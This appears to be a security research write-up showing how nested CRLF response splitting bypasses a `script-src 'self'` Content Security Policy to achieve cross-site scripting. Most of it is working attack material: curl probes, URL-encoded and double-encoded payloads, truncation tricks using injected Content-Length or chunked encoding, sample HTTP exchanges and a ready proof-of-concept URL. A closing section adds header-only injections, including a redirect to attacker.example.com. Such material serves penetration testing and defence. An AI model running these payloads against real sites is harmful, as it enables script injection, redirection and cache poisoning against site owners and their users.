# Nested Response Splitting as `script-src 'self'` CSP Gadget

## Overview

CRLF injection in response header + CSP restricts `script-src` to `'self'` → standard XSS fails. Nested response splitting turns CRLF into `script-src 'self'` gadget: browser loads 2nd request to same vulnerable endpoint w/ `Content-Type: text/javascript` injected → response treated as same-origin script CSP permits.

## Indicators of Vulnerability

- URL param/header value reflected unsanitized into response header
- `%0d%0a` (CRLF) → new header; `%0d%0a%0d%0a` → body injection
- CSP: `script-src 'self'`
- Double-encoded CRLF (`%250d%250a`) → server decodes 2nd time, re-triggers injection when URL fetched as resource

## Exploitation Methodology

1. **ID header-reflected param.**

   ```bash
   curl -v "https://target.example.com/static/file?type=text/html%0d%0aX-Injected:%20yes" 2>&1 \
     | grep -i "x-injected"
   ```

2. **Confirm body injection via double CRLF.**

   ```bash
   curl -v "https://target.example.com/static/file?type=text/html%0d%0a%0d%0aINJECTED_BODY" 2>&1
   ```

3. **Check CSP.**

   ```bash
   curl -s -I https://target.example.com/ | grep -i content-security-policy
   ```

4. **Construct outer injection.** Double CRLF → body w/ `<script src="...">`. `src` → same vulnerable endpoint w/ double-encoded CRLF.

   ```
   # Outer payload:
   text/html\r\n\r\n<script src="/static/file?type=text/javascript%250d%250a%250d%250aalert(origin)"></script>

   # URL-encoded:
   /static/file?type=text%2Fhtml%0d%0a%0d%0a%3Cscript+src%3D%22%2Fstatic%2Ffile%3Ftype%3Dtext%2Fjavascript%250d%250a%250d%250aalert(origin)%22%3E%3C%2Fscript%3E
   ```

5. **Nested behavior:** browser fetches `src`; server decodes `%250d%250a` → `%0d%0a` → `\r\n` → 2nd CRLF injection → `Content-Type: text/javascript`. CSP permits (same origin).

6. **Apply truncation** to prevent trailing junk causing JS syntax error.

### Conceptual Flow

```
Victim loads:
  /static/file?type=text/html\r\n\r\n<script src="/static/file?type=text/javascript%0d%0a%0d%0aalert(origin)"></script>

Browser sees HTML with <script src="...">, fetches src URL.
  %250d%250a server-decoded → %0d%0a → \r\n on browser fetch.

Second request returns:
  HTTP/1.x 200 OK
  Content-Type: text/javascript

  alert(origin)<trailing junk — must truncate>
```

## Truncation Techniques

### 1. Content-Length Injection

```
/static/file?type=text/javascript%0d%0aContent-Length:%2013%0d%0a%0d%0aalert(origin)
```

Response — browser reads only 13 bytes, discards trailing.

### 2. Transfer-Encoding: chunked Override

Per RFC 9112 §6.1, `Transfer-Encoding` overrides `Content-Length`:

```
HTTP/1.1 200 OK
Content-Length: 180
Content-Type: text/javascript
Transfer-Encoding: chunked

d
alert(origin)
0

```

### 3. Fixed Content-Length Padding

```javascript
alert(origin)//AAAAAAA...  // pad to match Content-Length byte count
```

## Example Requests and Responses

```http
GET /static/file?type=text%2Fhtml%0d%0a%0d%0a%3Cscript%20src%3D%22%2Fstatic%2Ffile%3Ftype%3Dtext%2Fjavascript%250d%250aContent-Length%3A%2013%250d%250a%250d%250aalert(origin)%22%3E%3C%2Fscript%3E HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK
Content-Type: text/html

<script src="/static/file?type=text/javascript%250d%250aContent-Length:%2013%250d%250a%250d%250aalert(origin)"></script>
```

```http
GET /static/file?type=text%2Fjavascript%0d%0aContent-Length%3A%2013%0d%0a%0d%0aalert(origin) HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK
Content-Type: text/javascript
Content-Length: 13

alert(origin)
```

## Validation

```bash
# Confirm CRLF injection
curl -v "https://target.example.com/static/file?type=text/html%0d%0aX-Test:%20injected" 2>&1 \
  | grep -i "x-test"

# Confirm body injection
curl -v "https://target.example.com/static/file?type=text/html%0d%0a%0d%0aBODY_TEST" 2>&1
```

**POC:**
```
https://target.example.com/static/file?type=text%2Fhtml%0d%0a%0d%0a%3Cscript+src%3D%22%2Fstatic%2Ffile%3Ftype%3Dtext%2Fjavascript%250d%250aContent-Length%3A%2013%250d%250a%250d%250aalert(origin)%22%3E%3C%2Fscript%3E
```

## Key Takeaways

- CRLF in header-reflected params bypasses `script-src 'self'` — browser fetches script from same origin.
- Where: params reflected into `Content-Type`, `Location`, `Set-Cookie`, custom response headers.
- Truncation required: without it, JS + original body = syntax error. Content-Length injection most reliable when header absent.
- Severity: P2.

## Bonus: Header-Only CRLF Injection

- `Referrer-Policy: unsafe-url` — leaks URL fragments via `Referer`
- `Refresh: 0; url=https://attacker.example.com/` — redirect
- `Cache-Control` / `X-Cache: HIT` — cache poisoning
